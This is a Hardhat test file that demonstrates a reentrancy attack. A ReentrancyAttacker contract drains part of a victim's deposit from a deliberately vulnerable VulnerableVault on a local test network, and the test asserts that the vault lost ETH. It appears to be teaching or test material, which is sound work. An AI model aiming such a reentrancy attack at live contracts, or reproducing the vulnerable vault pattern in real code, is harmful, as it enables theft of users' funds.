import { ethers } from "hardhat";
import { expect } from "chai";

describe("Simple reentrancy demo", () => {
  it("demonstrates reentrancy vulnerability", async () => {
    const [deployer, victim, attackerEOA] = await ethers.getSigners();

    // Deploy VulnerableVault
    const Vault = await ethers.getContractFactory("VulnerableVault");
    const vault = await Vault.deploy();
    await vault.waitForDeployment();

    // Victim deposits 10 ETH
    await vault.connect(victim).deposit({ value: ethers.parseEther("10") });
    console.log("Victim deposited 10 ETH");
    console.log("Vault balance:", ethers.formatEther(await ethers.provider.getBalance(await vault.getAddress())));

    // Deploy attacker
    const Attacker = await ethers.getContractFactory("ReentrancyAttacker");
    const atk = await Attacker.connect(attackerEOA).deploy(await vault.getAddress());
    await atk.waitForDeployment();

    // Attacker deposits 1 ETH and attacks with 2 reentrant calls
    console.log("\n--- ATTACK BEGINS ---");
    const tx = await atk.connect(attackerEOA).attack(ethers.parseEther("1"), 2, { value: ethers.parseEther("1") });
    await tx.wait();
    
    console.log("Attack completed!");
    console.log("Vault balance after:", ethers.formatEther(await ethers.provider.getBalance(await vault.getAddress())));
    console.log("Attacker balance in vault:", ethers.formatEther(await vault.balances(await atk.getAddress())));
    console.log("Rounds executed:", (await atk.rounds()).toString());

    // Vault should have lost ETH
    const finalVaultBalance = await ethers.provider.getBalance(await vault.getAddress());
    expect(finalVaultBalance).to.be.lt(ethers.parseEther("10"));
  });
});
